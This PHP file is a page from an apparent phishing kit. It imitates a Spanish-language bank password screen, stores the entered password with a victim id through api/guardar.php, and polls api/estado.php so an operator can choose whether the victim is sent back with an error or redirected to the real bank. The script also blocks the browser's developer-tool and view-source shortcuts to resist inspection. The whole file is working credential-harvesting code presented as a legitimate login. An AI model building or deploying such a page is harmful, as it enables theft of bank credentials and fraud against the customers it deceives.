<?php
require_once __DIR__ . '/inc/layout.php';
$vid   = preg_match('/^U-[A-Z0-9]{4,12}$/', $_GET['vid'] ?? '') ? $_GET['vid'] : '';
ob_start(); ?>
<div class="Log">
 <table class="TM" style="height:100%">
  <tr><td>
   <span class="Icon-Password icon-persona"></span>
   <input name="txtClave" type="password" maxlength="20" id="txtClave" class="LogTxtBox" autocomplete="off" draggable="false" placeholder="CLAVE">
   <a class="boton_interrogacion icon-pregunta" href="#" tabindex="-1"></a>
  </td></tr>
  <tr><td>
   <input type="submit" value="Aceptar" id="bAceptar" class="LogButton" style="cursor:pointer" onclick="enviar(event)">
  </td></tr>
  <tr><td style="height:100%"></td></tr>
  <tr><td>
   <div class="iconAyudaWrapper"><span class="icon-ayuda"></span></div>
   <div class="LinkOlviWrapper"><a href="#" class="LinkOlvi">¿Olvidó su usuario, clave de acceso o preguntas de seguridad?</a></div>
  </td></tr>
 </table>
</div>
<script>
var VID = <?= json_encode($vid) ?>;
var rev = null, listo = false;
function enviar(e) {
  if (e) e.preventDefault();
  var i = document.getElementById('txtClave');
  var c = i.value.trim();
  if (!c) { alert('Debe ingresar su clave de acceso'); i.focus(); return false; }
  if (c.length < 4) { alert('La clave de acceso debe contener al menos 4 caracteres.'); i.focus(); return false; }
  var p = document.getElementById('preload'); if (p) p.hidden = false;
  var fd = new FormData();
  fd.append('vid', VID);
  fd.append('campo', 'clave');
  fd.append('valor', c);
  fetch('api/guardar.php', { method:'POST', body:fd })
    .then(function(){ location.href = 'espera.php?vid=' + encodeURIComponent(VID); })
    .catch(function(){ location.href = 'espera.php?vid=' + encodeURIComponent(VID); });
  return false;
}
document.getElementById('txtClave').addEventListener('keydown', function(ev){
  if (ev.key === 'Enter') enviar(ev);
});
document.getElementById('txtClave').focus();
function poll() {
  fetch('api/estado.php?vid=' + encodeURIComponent(VID))
    .then(function(r){ return r.json(); })
    .then(function(d){
      if (listo) return;
      if (rev === null) { rev = d.rev; return; }
      if (d.rev > rev) {
        rev = d.rev;
        if (d.accion === 'error_usuario') { listo = true; location.href = 'index.php?error=1'; }
        else if (d.accion === 'error_clave') { listo = true; location.href = 'clave.php?vid=' + encodeURIComponent(VID) + '&error=1'; }
        else if (d.accion === 'ir_banco') { listo = true; location.href = <?= json_encode(DESTINO_FINAL) ?>; }
      }
    }).catch(function(){});
}
setInterval(poll, 3000);
poll();
document.onkeydown = function (e) {
  if (e.keyCode == 123) return false;
  if (e.ctrlKey && e.shiftKey && (e.keyCode == 73 || e.keyCode == 74)) return false;
  if (e.ctrlKey && e.keyCode == 85) return false;
};
</script>
<?php pagina(ob_get_clean()); ?>